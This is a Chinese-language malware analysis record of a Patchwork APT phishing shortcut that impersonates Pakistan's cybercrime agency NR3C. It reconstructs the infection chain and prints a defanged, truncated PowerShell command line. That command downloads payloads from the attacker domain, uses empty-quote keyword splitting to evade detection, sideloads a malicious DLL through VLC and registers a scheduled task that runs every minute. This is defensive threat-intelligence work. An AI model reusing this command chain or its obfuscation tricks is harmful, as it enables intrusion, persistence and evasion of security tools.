# [sample] Windows 2025-09 南亚 Patchwork APT 冒充巴基斯坦国家网警 nr3cgovpk[.]org 恶意 .lnk（空引号切片 + 展示 9_2025.pdf + VLC 侧载 + 分钟级计划任务实样）

* **攻击类型**：Windows 定向鱼叉攻击 · 恶意 `.lnk` 快捷方式投放器、PowerShell 空单引号切片混淆、VLC 白加黑 DLL 侧载与分钟级计划任务持久化
* **活跃时间与地区**：2025-09-13 捕获 · 南亚 / 巴基斯坦（冒充巴基斯坦国家网络犯罪响应中心 NR3C）· 单包实样体积 `3,292` 字节，内置构建机名 `desktop-4f6tsvl` 与 SID（与第 44 波冒充巴基斯坦内阁部门 `cabinetdivisionpakgov[.]org` 样本 `79192cba` 同属一套持续迭代的自动化 `.lnk` 构造方法）
* **涉事软件与样本**：恶意组织 `Patchwork`（又名 `Dropping Elephant`，家族标签 `Patchwork-NR3C-VLCSideload-LNK`）；伪装载体为 Microsoft Edge PDF 图标的 Windows `.lnk` 快捷方式；诱饵文档 `9_2025.pdf`；仿冒机构与载荷下载域名 `nr3cgovpk[.]org`（冒充巴基斯坦国家网络犯罪响应中心 NR3C）；白加黑利用程序与恶意组件 `C:\Windows\Tasks\vlc.exe`、`libvlc.dll`（原始下载无后缀载荷 `lama` / `lake`）；持久化计划任务 `WindowsErrorReport`；SHA-256：`2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb`；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Patchwork-NR3C-VLCSideload-LNK_2f329a1171d2_2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Patchwork-NR3C-VLCSideload-LNK_2f329a1171d2c6b1.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：官方网警身份冒充与伪装 PDF 快捷方式投递

* **行为序列与强迫交互**：
  1. `Patchwork` 组织面向巴基斯坦目标定向投递恶意 Windows 快捷方式（`.lnk`）文件，并将快捷方式图标伪装为 Microsoft Edge PDF 图标。
  2. 载体在文件主题与外联域名上冒充巴基斯坦国家网络犯罪响应中心（NR3C，`nr3cgovpk[.]org`），利用执法与网警权威背书诱导受害者双击打开。
* **真实诱骗原话 / 界面文案**：

> **【伪装机构与诱饵文件标识】**
> * `nr3cgovpk[.]org`（仿冒巴基斯坦国家网络犯罪响应中心 NR3C 官方域名）
> * `9_2025.pdf`（同步展示的真实诱饵 PDF 文档文件名）

#### 阶段 2：双击触发 PowerShell 空单引号切片混淆与诱饵掩护

* **行为序列与强迫交互**：
  1. 受害者双击运行伪装 `.lnk` 后，快捷方式调用 `powershell.exe` 执行内嵌命令链。
  2. 命令行通过空单引号切片混淆关键字（如 `iw''r`、`s''ap''s`、`r''e''n`、`c''p''i`、`&(g''cm sch*)`、`e''r''a''s''e`），从 `nr3cgovpk[.]org/download/fetch/...` 下载真实诱饵文档 `9_2025.pdf` 至公共目录并立即打开展示，以正常 PDF 阅读体验麻痹受害者。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：VLC 白加黑 DLL 侧载与分钟级计划任务持久化

* **行为序列与强迫交互**：
  1. 在展示诱饵文档的同时，PowerShell 脚本从远端下载无后缀载荷 `lama` 与 `lake`。
  2. 脚本将下载文件落地至 `C:\Windows\Tasks\` 目录并就地重命名为 `vlc.exe` 与恶意 `libvlc.dll`，借助白程序 `vlc.exe` 实施 DLL 侧载。
  3. 随后执行 `&(g''cm sch*) /c''r''e''a''t''e /S''c minute /''t''n WindowsErrorReport /t''r $c\Tasks\vlc /f`，注册名为 `WindowsErrorReport`、每分钟运行一次的计划任务实现高频持久化。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：自清理抹痕与持续窃密回连

* **行为序列与强迫交互**：
  1. 脚本将已下载的真实 `9_2025.pdf` 复制到当前目录，并执行 `e''r''a''s''e *d?[.]?n?` 抹除恶意 `.lnk` 自身，制造“原位置就是一个普通 PDF 文件”的假象。
  2. 后台由 `WindowsErrorReport` 计划任务每分钟拉起 `C:\Windows\Tasks\vlc.exe` 加载恶意 `libvlc.dll`，维持持久化控制与窃密活动。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **文件结构与构建元数据**：
  * LNK 魔数 `4c000000`，样本大小 `3,292` 字节；文件内保留构建机名 `desktop-4f6tsvl` 与对应 SID，与第 44 波冒充 `cabinetdivisionpakgov[.]org` 样本 `79192cba` 同源。
  * 字节扫描可检出 `powershell[.]exe` 及 `WindowsPowerShell` 绝对路径字符串（受快捷方式参数编码与结构分布影响，常规纯文本字符比率约 `0.437`，明文可见串较少）。
* **命令行取证与空单引号切片混淆片段**：
  * 命令行核心执行链：
    ```powershell
    iw''r $a//nr3cgovpk[.]org/download/fetch/... -OutFile $b\Public\9_2025[.]pdf; s''ap''s ...; r''e''n ... vlc[.]exe / libvlc[.]dll; &(g''cm sch*) /c''r''e''a''t''e /S''c minute /''t''n WindowsErrorReport /t''r $c\Tasks\vlc /f; e''r''a''s''e *d?[.]?n?
    ```
  * 对抗特征：利用 PowerShell 空单引号 `''` 自动拼接特性拆分 `iwr`、`saps`、`ren`、`cpi`、`schtasks`、`/create`、`/sc`、`/tn`、`/tr`、`erase` 等关键字，并使用 `&(g''cm sch*)` 通配符动态解析 `schtasks` 命令，规避对明文下载与计划任务参数的静态特征检测。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * （原文未附外部网页报告链接，本档案依据关联事件主线及本地样本静态分析整理）
* **真实下载样本**：
  * MalwareBazaar（`SHA-256`）：[`2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb`](https://bazaar.abuse.ch/sample/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb/)
  * 本地样本总库（原始归档）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Patchwork-NR3C-VLCSideload-LNK_2f329a1171d2_2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.zip`
  * 本地样本总库（解压载荷）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Patchwork-NR3C-VLCSideload-LNK_2f329a1171d2c6b1.lnk`
